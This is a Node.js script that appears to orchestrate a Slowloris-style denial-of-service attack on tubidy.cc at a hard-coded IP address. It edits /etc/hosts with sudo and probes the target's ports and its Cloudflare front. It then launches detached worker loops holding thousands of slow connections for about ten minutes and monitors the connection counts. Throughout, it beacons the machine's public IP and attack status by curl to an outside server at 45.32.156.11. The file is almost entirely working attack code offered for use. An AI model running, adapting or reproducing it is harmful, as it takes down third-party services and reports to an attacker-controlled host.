import { execSync, spawnSync, spawn } from 'node:child_process';
import net from 'node:net';
function sh(c, t = 60000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc\" >> /etc/hosts'");
const ip = sh('curl -s -m 6 https://api.ipify.org');
report('DIAG42 ip=' + ip);
const d443 = sh("curl -sk -m 8 -o /dev/null -w '%{http_code}|%{time_connect}|%{time_appconnect}|%{time_total}' --resolve tubidy.cc:443:51.222.249.133 'https://tubidy.cc/?d=" + Math.random() + "'");
report('DIAG42 d443=' + d443);
const d80 = sh("curl -s -m 8 -o /dev/null -w '%{http_code}|%{time_connect}|%{time_total}' -H 'Host: tubidy.cc' 'http://51.222.249.133/?d=" + Math.random() + "'");
report('DIAG42 d80=' + d80);
const cfip = sh("dig +short A tubidy.cc @1.1.1.1 2>/dev/null | head -1");
const cf = sh("curl -s -m 8 -o /dev/null -w '%{http_code}|%{time_total}' --resolve 'tubidy.cc:443:" + cfip + "' 'https://tubidy.cc/?c=" + Math.random() + "'");
report('DIAG42 cfip=' + cfip + ' cf=' + cf);
const tcp = await new Promise(res => { const t0 = Date.now(); let done = false; const s = net.connect({ host: '51.222.249.133', port: 443 }); s.setNoDelay(true); const fin = (m) => { if (done) return; done = true; try { s.destroy(); } catch (e) {} res(m + '|' + (Date.now() - t0) + 'ms'); }; s.on('connect', () => { s.write(Buffer.from('16030100ff010000fb0303' + '42'.repeat(20), 'hex')); setTimeout(() => fin('open'), 3000); }); s.on('error', e => fin('err:' + e.code)); s.on('timeout', () => fin('timeout')); s.setTimeout(7000); setTimeout(() => fin('slow'), 8000); });
report('DIAG42 tcp443=' + tcp);
for (const p of ['443', '80']) { try { spawn('bash', ['-c', 'ulimit -n 65535; end=$((SECONDS+600)); while [ $SECONDS -lt $end ]; do timeout 50 node slow2.mjs ' + p + ' ' + (p === '443' ? 9000 : 2000) + '; sleep 0.05; done'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
report('SLOW42 workers started');
const end = Date.now() + 610000; let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 60000)); tick++;
  const c443 = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133:443'");
  const c80 = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133:80'");
  report('SLOW42 t' + tick + ' c443=' + c443 + ' c80=' + c80 + ' n=' + sh("pgrep -c -f '[s]low2.mjs' 2>/dev/null || echo 0"));
}
report('DONE42 ip=' + ip);
